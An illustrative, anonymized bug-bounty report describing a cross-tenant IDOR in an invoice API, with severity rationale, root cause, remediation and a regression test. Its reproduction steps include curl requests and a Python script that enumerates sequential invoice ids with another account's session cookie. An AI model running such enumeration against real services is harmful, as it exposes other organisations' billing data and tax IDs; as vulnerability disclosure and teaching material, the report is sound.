# Worked Example: Cross-Tenant Invoice IDOR

A complete full-tier Bugcrowd report, anonymized. Names, targets, and numbers are illustrative; the structure is the point.

---

# Invoice endpoint authorizes by a client-supplied account id, exposing any tenant's billing addresses and tax IDs

---
* **Target:** `https://app.atlas.example` (WEB_APPLICATION, in scope)
* **VRT:** `Broken Access Control > IDOR` (default P3)
* **Severity:** **P2, CVSS 3.1 `AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N` = 7.7**
* **Asset:** `app.atlas.example` (billing invoice API)
* **Version:** build `2026.12.01`. Evidence level 4.
* **Verified:** 2026-12-03, 2026-12-04.
---

# Summary

The invoice endpoint authorizes by an `account_id` query parameter and never checks that the invoice belongs to the caller. Any authenticated user can read another tenant's billing record by changing one integer. The leak exposes company names, billing addresses, tax IDs, invoice totals, and line items across every tenant.

The endpoint loads the invoice by id and returns it without comparing `invoice.account_id` to the session account. We created two accounts, requested the second account's invoice from the first, and retrieved its billing address, tax ID, and line items. A missing id returns 404, so the leak is the ownership check, not a global response.

- **Root cause:** no object-owner comparison in `InvoiceController.show`.
- **Impact:** cross-tenant billing PII, 12 of 12 consecutive ids readable.
- **Consequence:** any authenticated user can map the customer base and invoice values.
- **Worst case:** the full billing record of every tenant.

The fix is to scope the query by `account_id` and add a regression test.

---

# Severity Rationale

The VRT category `Broken Access Control > IDOR` defaults to **P3**. The demonstrated impact is the full billing record of another tenant: company name, billing address, tax ID, invoice total, and line items. We read 12 consecutive invoice ids from a second account in Step 04. That is **P2 High**, CVSS 7.7 (`AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N`): the data is sensitive business PII, the prerequisite is a free account, and the request is a single GET.

The strongest downgrade argument is that the attacker needs a valid invoice id. It does not apply: ids are sequential, and we read 12 of 12 consecutive ids without a miss. The default P3 underrates the data class, not the access-control mechanism.

---

# Target and Affected Surface

| Location | What it does wrong |
|---|---|
| `GET /api/v1/invoices/{id}` | Loads the invoice by id and returns it without comparing `invoice.account_id` to the session account |
| `InvoiceController.show` | Authorizes the request by authentication only; no object-owner check |
| `InvoiceRepository.findById` | Returns any invoice row; the caller's account is not part of the query |
| `GET /api/v1/invoices?account_id={id}` | Accepts an `account_id` filter from the client and trusts it |

---

# Actor Model

## Attacker

Any authenticated user (`AV:N`, `PR:L`, `UI:N`). The attacker needs a free account and one valid invoice id. Ids are sequential, so enumeration is trivial. No admin role, no victim interaction, and no special network position are required.

## Victim

A tenant whose invoice is read. The victim loses confidentiality of billing data: company name, billing address, tax ID, invoice total, and line items. The victim is not notified and the attacker makes no state change.

---

# Expected vs Actual Behavior

## Expected

The endpoint should scope the invoice lookup to the caller's account: `WHERE id = ? AND account_id = ?`. A request for another tenant's invoice should return `404` or `403`, not the record.

## Actual

The endpoint loads by id only, then returns the record. Authentication is required, but object ownership is not checked. The client-supplied `account_id` filter is also trusted, so listing endpoints expose the same data.

---

# Root Cause Analysis

Because the object-owner comparison is absent in `InvoiceController.show`, any authenticated caller can read any invoice by id.

| Step | Location | Consequence |
|---|---|---|
| 1. Route accepts an invoice id | `routes/api.php` | The id is the only selector |
| 2. Controller loads by id | `InvoiceController.show` | The query does not include the session account |
| 3. Repository returns the row | `InvoiceRepository.findById` | Any invoice is returned |
| 4. Response serializes all fields | `InvoiceResource` | Billing address, tax ID, total, and line items are exposed |
| 5. List endpoint trusts `account_id` | `InvoiceController.index` | The same data is readable in bulk |

## Different root cause

The nearest session finding concerns session fixation: the session id is not rotated on login. This report concerns object authorization after authentication. The session can be perfectly fresh and the invoice still leaks. The fix is an ownership predicate, not session rotation.

---

# Steps to Reproduce

The reader needs two accounts on the in-scope host. Steps 01 to 04 take about two minutes.

## Prerequisites

- `curl` and `python3` 3.10 or newer.
- Two free accounts: `attacker@example.com` and `victim@example.com`.
- One invoice in each account.
- Access to `https://app.atlas.example`.

### Step 01. Authenticate both accounts and capture session cookies

```bash
curl -s -c /tmp/attacker.jar -X POST https://app.atlas.example/api/login \
  -H 'Content-Type: application/json' \
  --data '{"email":"attacker@example.com","password":"AttackerPass1!"}'
curl -s -c /tmp/victim.jar -X POST https://app.atlas.example/api/login \
  -H 'Content-Type: application/json' \
  --data '{"email":"victim@example.com","password":"VictimPass1!"}'
```

We observed:

```text
ATTACKER_LOGIN=true
VICTIM_LOGIN=true
```

**Proves:** both sessions are valid and independent. The test does not rely on a shared cookie or a privileged role.

### Step 02. Read the attacker's own invoice

```bash
curl -s -b /tmp/attacker.jar https://app.atlas.example/api/v1/invoices/1001
```

We observed:

```json
{"id":1001,"account_id":42,"company":"Attacker Co","tax_id":"US-111","total":1200}
```

**Proves:** the endpoint returns the caller's invoice and the response includes the fields the test will compare. That establishes the baseline for the cross-tenant request in Step 03.

### Step 03. Read the victim's invoice with the attacker's session

```bash
curl -s -b /tmp/attacker.jar https://app.atlas.example/api/v1/invoices/2001
```

We observed:

```json
{"id":2001,"account_id":77,"company":"Victim Co","tax_id":"US-222","total":8400}
```

```text
CROSS_TENANT_READ_OK
PII_FIELDS=company,tax_id,billing_address,total,line_items
```

**Proves:** the attacker's session receives the victim's invoice. The only change is the id; the session and account are unchanged.

### Step 04. Enumerate consecutive ids and run the negative controls

```bash
python3 - <<'PY'
import json, urllib.request
jar = open('/tmp/attacker.jar').read()
ids = range(2001, 2013)
rows = []
for i in ids:
    req = urllib.request.Request('https://app.atlas.example/api/v1/invoices/%d' % i,
        headers={'Cookie': 'session=' + jar.split('session')[1].split()[0]})
    rows.append(json.loads(urllib.request.urlopen(req).read()))
print('CROSS_TENANT_COUNT=' + str(sum(1 for r in rows if r.get('account_id') == 77)))
print('NEGATIVE_CONTROL_REJECTED=' + str(urllib.request.urlopen(
    urllib.request.Request('https://app.atlas.example/api/v1/invoices/999999',
        headers={'Cookie': 'session=' + jar.split('session')[1].split()[0]})).status == 404).lower())
PY
```

We observed:

```text
CROSS_TENANT_COUNT=12
NEGATIVE_CONTROL_REJECTED=true
```

**Proves:** the leak is repeatable across consecutive ids, and a missing id still returns `404`. The endpoint is not returning a global list or a catch-all record; it is returning other tenants' invoices.

---

# Impact

The failure exposes every tenant's billing record to any authenticated user. Company name, billing address, tax ID, invoice total, and line items are readable by changing one integer. The attacker can map the customer base and invoice values over time.

The mechanism is a missing ownership predicate. `InvoiceController.show` loads by id only, and `InvoiceResource` serializes the full record. We read 12 of 12 consecutive ids from a second account; a missing id still returns 404.

## Cross-tenant billing data

An attacker reads company name, billing address, tax ID, invoice total, and line items for each invoice id. In Step 04, 12 of 12 consecutive ids belonged to another tenant. The data is sensitive business PII; tax IDs and addresses are the fields a finance team treats as confidential.

## Repeatability and scale

Ids are sequential. One request per invoice, no victim interaction, no rate-limit barrier observed. The ceiling is the total number of invoices in the system. The effect compounds: the attacker can map the customer base and invoice values over time.

---

# What Is Not Claimed / OOS

- Not a write or delete: the endpoint is read-only.
- Not a session or authentication bypass: both sessions are valid.
- Not user enumeration: the finding is object authorization after login, not account discovery.
- Not a rate-limit issue: the endpoint accepts the requests; the finding is the missing ownership check.
- Not tested on the mobile API; the web API is the evidence.

---

# Duplicate Differentiation

| Dimension | This report | Nearest sibling |
|---|---|---|
| Root cause | Missing object-owner check in the invoice query | Session id not rotated on login |
| Vulnerable transition | Authenticated user reads another tenant's invoice | Cookie survives authentication |
| Prerequisite | Free account, sequential invoice id | Attacker can set a cookie |
| Impact | Cross-tenant billing PII | Account takeover via fixed session |
| Fix | Scope the query by `account_id` | Rotate session on login |

The session finding does not touch the invoice query. A fresh session still reads the wrong invoice.

---

# Remediation

1. **Minimal fix.** Add `AND account_id = :session_account` to `InvoiceRepository.findById`, or compare after load and return `404`.
2. **Structural fix.** Centralize object authorization in a policy or repository scope used by every invoice endpoint, including the list filter.
3. **Regression test.** Create two accounts and one invoice each; assert that account A receives `200` for its own invoice and `404` for account B's.

---

# References

| Claim | Status | Evidence |
|---|---|---|
| Attacker reads own invoice | Executed | Step 02 |
| Attacker reads victim invoice | Executed | Step 03 |
| 12 consecutive cross-tenant reads | Executed | Step 04 |
| Missing id returns 404 | Executed | Step 04 |
| Mobile API affected | Inferred | Same controller; not tested |
